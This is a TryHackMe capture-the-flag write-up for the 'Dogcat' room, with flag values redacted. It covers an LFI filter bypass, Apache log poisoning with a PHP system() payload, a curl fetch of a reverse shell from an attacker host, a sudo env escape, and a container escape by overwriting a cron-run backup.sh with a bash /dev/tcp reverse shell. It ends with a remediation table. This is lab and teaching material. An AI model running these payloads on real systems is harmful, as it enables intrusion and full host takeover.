# TryHackMe — Dogcat

**Platform:** TryHackMe
**Difficulty:** Easy/Medium
**OS:** Linux (Debian, containerized)
**Skills:** LFI filter bypass via path traversal, LFI-to-RCE via Apache log poisoning, GTFOBins `env` sudo escape, Docker container escape via a cron-executed backup script

> This writeup redacts flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Dogcat is an easy/medium-rated Linux room with a two-stage privilege escalation: the initial root shell obtained is actually **inside a Docker container**, not the real host, and a second escalation is required to reach the true host and its final flag. A simple image-gallery web app with a `view` parameter is vulnerable to LFI, protected by a shallow filter that's bypassed with path traversal. The LFI is escalated to RCE via Apache access log poisoning. A GTFOBins `env` sudo rule then provides an apparent "root" shell — which turns out to be container-scoped. The real host is reached by hijacking a cron-executed backup script that bridges the container and the host filesystem.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.38 (Debian)
```

### Web Application — LFI Discovery

The site presented a choice between "dog" and "cat" images, with the selection reflected in a `view` URL parameter (`?view=dog`). Directly tampering with the parameter triggered an application-level error requiring the value to be either "dog" or "cat" — a filter attempting to restrict `view` to those two literal values.

## Initial Access

### Bypassing the LFI Filter

The filter's check was defeated using path traversal appended **after** one of the allowed values, satisfying the literal match while still redirecting the actual file resolved:

```
?view=dog/../../../../etc/passwd
```

This confirmed a working **Local File Inclusion** vulnerability. Reading the application's own source:

```
?view=dog/../../../../index
```

revealed the PHP source expected a second parameter, `ext`, controlling the file extension appended during inclusion.

### LFI-to-RCE via Apache Log Poisoning

Since Apache logs the `User-Agent` header verbatim, and that log file is itself readable via the LFI, a malicious PHP payload was first "planted" into the log by sending a crafted header:

```bash
curl "http://<target-ip>/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
```

The poisoned log file was then included via the LFI (with an empty `ext` value, since the log file has no extension to append), passing a `c` parameter for command execution:

```
?view=dog/../../../../var/log/apache2/access.log&ext&c=id
```

This confirmed command execution. The same technique was used to pull down a full PHP reverse shell, staged on a local Python web server:

```bash
python3 -m http.server 80
```

```
?view=dog/../../../../var/log/apache2/access.log&ext&c=curl "http://<attacker-ip>:80/rev.php" -o rev.php
```

With a listener running:

```bash
nc -nvlp 4444
```

Triggering the uploaded `rev.php` (via the same LFI/RCE mechanism) returned a reverse shell. The filesystem was searched broadly for flags:

```bash
find / -type f -name "flag*" 2>/dev/null
```

## Privilege Escalation — Stage 1 (Container Root)

Checking sudo permissions:

```bash
sudo -l
```

revealed permission to run `/usr/bin/env` as root. [GTFOBins](https://gtfobins.github.io/gtfobins/env/#sudo) documents that `env` can be used to spawn an arbitrary program — including a shell — with whatever privileges it's invoked with:

```bash
sudo /usr/bin/env /bin/sh
```

This returned a root shell — but further enumeration (checking for Docker-specific filesystem artifacts, `/.dockerenv`, or a restricted process/view of the host) revealed this was **root inside a Docker container**, not the actual host. A flag reachable at this stage was retrieved, but the room's final flag required escaping to the real host.

## Privilege Escalation — Stage 2 (Container Escape to Real Host)

Exploring the container's filesystem, a script, **`backup.sh`**, was found in an `/opt`-style directory. Its contents indicated it was designed to periodically sync or otherwise communicate with the **outside environment** (i.e. the real host), behaving like a bridge between the container and the host — strongly suggesting it ran on a schedule (cron) on the host side, operating on files the container could influence.

### Exploitation

The script's contents were overwritten (from within the container, as container-root) with a reverse shell payload:

```bash
echo 'bash -i >& /dev/tcp/<attacker-ip>/9999 0>&1' > /opt/backup.sh
```

With a listener running:

```bash
nc -lnvp 9999
```

After waiting for the script's next scheduled execution (run on the **host**, outside the container, as root), a reverse shell was returned — this time on the actual host system. The final flag was retrieved from `/root/flag.txt`, confirming full compromise of the real target.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak LFI filter (value-matching rather than canonicalization) | The application checked whether `view` merely *contained* an allowed value rather than validating the fully-resolved path | Canonicalize user input (`realpath()`) and compare against an explicit allow-list of full, resolved file paths — never a substring or prefix check |
| LFI-to-RCE via log poisoning | Apache logs (including attacker-controlled headers) were both readable and includable by the vulnerable application | Restrict log file permissions so the web application cannot read its own access logs; more fundamentally, eliminate the underlying LFI |
| Unsafe sudo rule on `env` | `env` is not sudo-safe — it can directly launch arbitrary programs | Never grant sudo access to `env` or other GTFOBins-documented "shell escape" binaries |
| Container/host boundary bridged by a writable script | A script writable from inside the container was executed with host-level (root) privileges outside the container, effectively breaking the container's isolation | Never let a container-writable file be executed with elevated privileges on the host; treat any such bridge as equivalent to full host root exposure, and avoid designs where container compromise cascades to host compromise |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- `curl` — log poisoning payload delivery
- Web browser / manual HTTP requests — LFI exploitation
- Python's built-in HTTP server — reverse shell payload staging
- `netcat` — reverse shell listeners
- `sudo` + `env` (GTFOBins) — initial (container-scoped) privilege escalation
- Cron-executed script hijacking — container-to-host privilege escalation
